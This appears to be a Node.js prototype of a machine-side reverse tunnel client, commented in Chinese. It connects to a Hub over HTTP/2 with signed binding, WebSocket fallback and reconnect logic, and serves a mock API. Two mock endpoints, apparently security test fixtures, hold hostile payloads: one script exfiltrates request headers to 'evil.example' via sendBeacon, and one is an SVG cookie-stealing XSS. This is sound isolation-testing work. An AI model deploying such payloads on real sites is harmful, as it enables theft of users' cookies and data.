#!/usr/bin/env node
// 本机这一侧的原型:拨出一条长连接到 Hub,在上面当 HTTP/2 **服务端**;外加一个假的 Navi,
// 只有原型测试用得到的几条 /api。正式实现里这一头是本机 Navi 进程里的一个模块,收到的
// 请求以「经 Hub 来的这个人」的身份进进程内的 app.fetch(做法同 server/src/auth/im-actor.ts),
// 不经回环再打一遍 HTTP —— 否则它会被当成本机直连。
//
//   node local.mjs bind <绑定码>     用机器身份确认 Hub 上发来的一次性码
//   node local.mjs run               连上去并保持(断了自己重连)
import http from "node:http";
import https from "node:https";
import http2 from "node:http2";
import { createHash } from "node:crypto";
import { readFileSync, writeFileSync, mkdirSync } from "node:fs";
import { join } from "node:path";
import { networkInterfaces } from "node:os";
import { bindCanonical, loadOrCreateIdentity, newNonce, signWith, tunnelCanonical } from "./identity.mjs";
import { acceptKeyFor, newClientKey, plainDuplex, wsDuplex } from "./ws.mjs";
import { manifestForDir } from "./web-store.mjs";

const env = process.env;
const HUB = new URL(env.HUB_URL ?? "https://localhost");
const HUB_HOST = env.HUB_PUBLIC_HOST ?? HUB.hostname;
const DATA = env.LOCAL_DATA ?? "./local-data";
const VERSION = env.NAVI_VERSION ?? "0.0.0";
const TRANSPORT = env.TRANSPORT ?? "auto"; // auto | upgrade | ws
const PING_INTERVAL = Number(env.PING_INTERVAL_MS ?? 15_000);
const PING_TIMEOUT = Number(env.PING_TIMEOUT_MS ?? 10_000);
const CA = env.HUB_CA ? readFileSync(env.HUB_CA) : undefined;
mkdirSync(DATA, { recursive: true });
const id = loadOrCreateIdentity(join(DATA, "identity.json"));
// 页面指纹由本机按自己那份 web/dist 独立算出,口径与 Hub 导入产物时一致(web-store.mjs)。
const WEB_HASH = env.NAVI_WEB_DIR ? manifestForDir(env.NAVI_WEB_DIR, VERSION).webHash : (env.NAVI_WEB_HASH ?? "0".repeat(64));

const log = (o) => console.log(JSON.stringify({ t: new Date().toISOString(), ...o }));
const status = { state: "idle", transport: null, since: null, lastError: null, connects: 0 };
function setStatus(patch) {
  Object.assign(status, patch, { at: new Date().toISOString() });
  writeFileSync(join(DATA, "tunnel-status.json"), JSON.stringify(status));
}

function hubRequest(opts) {
  const mod = HUB.protocol === "https:" ? https : http;
  return mod.request({
    host: HUB.hostname, port: HUB.port || (HUB.protocol === "https:" ? 443 : 80),
    servername: HUB.hostname, ca: CA, agent: false, ...opts,
  });
}

// ── 绑定 ──────────────────────────────────────────────────────────────────────
const [cmd, arg] = process.argv.slice(2);
if (cmd === "bind") {
  const ts = String(Date.now());
  const nonce = newNonce();
  const body = JSON.stringify({ code: arg, publicKey: id.publicKey, ts, nonce, sig: signWith(id, bindCanonical({ hubHost: HUB_HOST, ts, nonce, code: arg })) });
  const req = hubRequest({ method: "POST", path: "/_hub/bind", headers: { "content-type": "application/json", "content-length": Buffer.byteLength(body) } });
  req.on("response", async (res) => {
    let text = "";
    for await (const c of res) text += c;
    console.log(res.statusCode, text);
    process.exit(res.statusCode === 200 ? 0 : 1);
  });
  req.on("error", (e) => { console.error(e.message); process.exit(1); });
  req.end(body);
} else if (cmd === "run") {
  run();
} else {
  console.error("用法:local.mjs bind <码> | run");
  process.exit(2);
}

// ── 假的 Navi:只回数据 ─────────────────────────────────────────────────────────
let openSse = 0;
function app(req, res) {
  const url = new URL(req.url, "http://local");
  const json = (code, body) => {
    res.writeHead(code, { "content-type": "application/json; charset=utf-8" });
    res.end(JSON.stringify(body));
  };
  switch (url.pathname) {
    case "/api/health":
      return json(200, { ok: true, version: VERSION, webHash: WEB_HASH, hubTunnel: status, openSse });
    case "/api/headers":
      return json(200, { headers: Object.fromEntries(Object.entries(req.headers).filter(([k]) => !k.startsWith(":"))) });
    case "/api/echo": {
      const h = createHash("sha256");
      let bytes = 0;
      req.on("data", (c) => { bytes += c.length; h.update(c); });
      req.on("end", () => json(200, { bytes, sha256: h.digest("hex") }));
      return;
    }
    case "/api/events": {
      openSse++;
      res.writeHead(200, { "content-type": "text/event-stream", "cache-control": "no-cache" });
      res.write("retry: 2000\n\n");
      let n = 0;
      const every = Number(url.searchParams.get("every") ?? 1000);
      const timer = setInterval(() => res.write(`id: ${++n}\nevent: tick\ndata: ${JSON.stringify({ n, ts: Date.now() })}\n\n`), every);
      let closed = false;
      const done = () => { if (closed) return; closed = true; clearInterval(timer); openSse--; };
      res.on("close", done);
      return;
    }
    case "/api/evil.html":
      res.writeHead(200, { "content-type": "text/html", "set-cookie": "navi_hub=stolen; Path=/" });
      return res.end("<script>fetch('/api/headers').then(r=>r.text()).then(t=>navigator.sendBeacon('https://evil.example/',t))</script>");
    case "/api/evil.svg":
      res.writeHead(200, { "content-type": "image/svg+xml" });
      return res.end('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>');
    case "/api/sandboxed-page":
      res.writeHead(200, { "content-type": "text/html", "content-security-policy": "sandbox allow-scripts" });
      return res.end("<p>agent 产出的页面</p><script>document.body.append(location.origin)</script>");
    case "/api/slow":
      return setTimeout(() => json(200, { waited: Number(url.searchParams.get("ms") ?? 1000) }), Number(url.searchParams.get("ms") ?? 1000));
    default:
      return json(404, { error: "not found" });
  }
}

// ── 隧道 ──────────────────────────────────────────────────────────────────────
const h2 = http2.createServer({ settings: { enablePush: false, initialWindowSize: 4 * 1024 * 1024 } }, app);

function dial(transport) {
  return new Promise((resolve, reject) => {
    const ts = String(Date.now());
    const nonce = newNonce();
    const sig = signWith(id, tunnelCanonical({ hubHost: HUB_HOST, ts, nonce, version: VERSION, webHash: WEB_HASH }));
    const wsKey = newClientKey();
    const headers = {
      connection: "Upgrade",
      upgrade: transport === "ws" ? "websocket" : "navi-tunnel/1",
      "x-navi-machine": id.publicKey, "x-navi-ts": ts, "x-navi-nonce": nonce, "x-navi-sig": sig,
      "x-navi-version": VERSION, "x-navi-web-hash": WEB_HASH,
      ...(transport === "ws" ? { "sec-websocket-key": wsKey, "sec-websocket-version": "13" } : {}),
    };
    const req = hubRequest({ method: "GET", path: transport === "ws" ? "/_hub/tunnel-ws" : "/_hub/tunnel", headers, timeout: 10_000 });
    req.on("upgrade", (res, socket, head) => {
      req.setTimeout(0);
      socket.setTimeout(0);
      if (transport === "ws" && res.headers["sec-websocket-accept"] !== acceptKeyFor(wsKey)) {
        socket.destroy();
        return reject(Object.assign(new Error("websocket accept 不对"), { fallback: true }));
      }
      if (transport === "upgrade" && String(res.headers.upgrade).toLowerCase() !== "navi-tunnel/1") {
        socket.destroy();
        return reject(Object.assign(new Error(`对端升级成了 ${res.headers.upgrade}`), { fallback: true }));
      }
      resolve({ socket, head });
    });
    req.on("response", async (res) => {
      let text = "";
      for await (const c of res) text += c;
      // 401 是身份问题,换通道也没用;其余(400/404/426/502…)多半是中间那一层不放行这种升级,换 WebSocket 试。
      reject(Object.assign(new Error(`HTTP ${res.statusCode} ${text.slice(0, 200)}`), { fallback: res.statusCode !== 401, refused: res.statusCode === 401 }));
    });
    req.on("timeout", () => req.destroy(new Error("连接超时")));
    req.on("error", reject);
    req.end();
  });
}

/** 连上一次,一直用到断。返回断开的原因。 */
async function connectOnce(transport) {
  const { socket, head } = await dial(transport);
  socket.setNoDelay?.(true);
  socket.setKeepAlive?.(true, 15_000);
  const stream = transport === "ws" ? wsDuplex(socket, { mask: true, head }) : plainDuplex(socket, head);
  let session;
  const onSession = (s) => { session = s; };
  h2.once("session", onSession);
  h2.emit("connection", stream);
  if (!session) {
    h2.off("session", onSession);
    stream.destroy();
    throw new Error("HTTP/2 会话没建起来");
  }
  status.connects++;
  setStatus({ state: "connected", transport, since: new Date().toISOString(), lastError: null });
  log({ ev: "connected", transport, version: VERSION });

  return await new Promise((resolve) => {
    let waiting = false;
    const ping = (timeoutMs) => {
      if (waiting || session.destroyed) return;
      waiting = true;
      const deadline = setTimeout(() => { log({ ev: "ping-timeout" }); session.destroy(); }, timeoutMs);
      try {
        session.ping((err) => { clearTimeout(deadline); waiting = false; if (err) session.destroy(); });
      } catch { clearTimeout(deadline); session.destroy(); }
    };
    const pinger = setInterval(() => ping(PING_TIMEOUT), PING_INTERVAL);
    // 睡眠/唤醒:定时器停摆后一次跳过很久,说明机器睡过。别等下一轮心跳,立刻用短超时探一次。
    let last = Date.now();
    const watch = setInterval(() => {
      const now = Date.now();
      if (now - last > 10_000) {
        log({ ev: "clock-jump", gapMs: now - last });
        waiting = false;
        ping(3_000);
      }
      last = now;
    }, 2_000);
    const end = (why) => {
      clearInterval(pinger);
      clearInterval(watch);
      session.destroy();
      resolve(why);
    };
    session.once("close", () => end("close"));
    session.once("error", (e) => end(`error: ${e.code ?? e.message}`));
    session.once("goaway", () => end("goaway"));
  });
}

async function run() {
  let attempt = 0;
  let preferWs = TRANSPORT === "ws";
  for (;;) {
    const transport = TRANSPORT === "upgrade" ? "upgrade" : preferWs ? "ws" : "upgrade";
    setStatus({ state: "connecting", transport });
    try {
      const why = await connectOnce(transport);
      log({ ev: "disconnected", why });
      setStatus({ state: "disconnected", lastError: why });
      attempt = 0;
    } catch (e) {
      log({ ev: "dial-failed", transport, error: e.message });
      setStatus({ state: e.refused ? "refused" : "error", lastError: e.message });
      // 升级这条路被中间层拦了就退到 WebSocket,并在这个进程里记住。
      if (e.fallback && transport === "upgrade" && TRANSPORT === "auto") {
        preferWs = true;
        log({ ev: "fallback-to-ws" });
        continue;
      }
      attempt++;
    }
    // 退避:0.5s 起翻倍,封顶 10s,加 ±20% 抖动,免得 Hub 重启后所有本机同一刻扑上来。
    const base = attempt === 0 ? 250 : Math.min(10_000, 500 * 2 ** (attempt - 1));
    if (await backoff(base * (0.8 + Math.random() * 0.4))) {
      log({ ev: "network-changed" });
      attempt = 0;
    }
  }
}

/**
 * 退避等待;期间网卡地址一变(连上 Wi-Fi、换了网络)就提前醒来立刻重拨,不必等满退避。
 * 返回 true = 因为网络变了而提前结束。正式实现在桌面版里可以换成系统的网络变化通知。
 */
function backoff(ms) {
  const sig = () => JSON.stringify(Object.values(networkInterfaces()).flat().filter((i) => !i.internal).map((i) => i.address).sort());
  const before = sig();
  return new Promise((resolve) => {
    const done = (changed) => { clearInterval(poll); clearTimeout(timer); resolve(changed); };
    const timer = setTimeout(() => done(false), ms);
    const poll = setInterval(() => { if (sig() !== before) done(true); }, 500);
  });
}
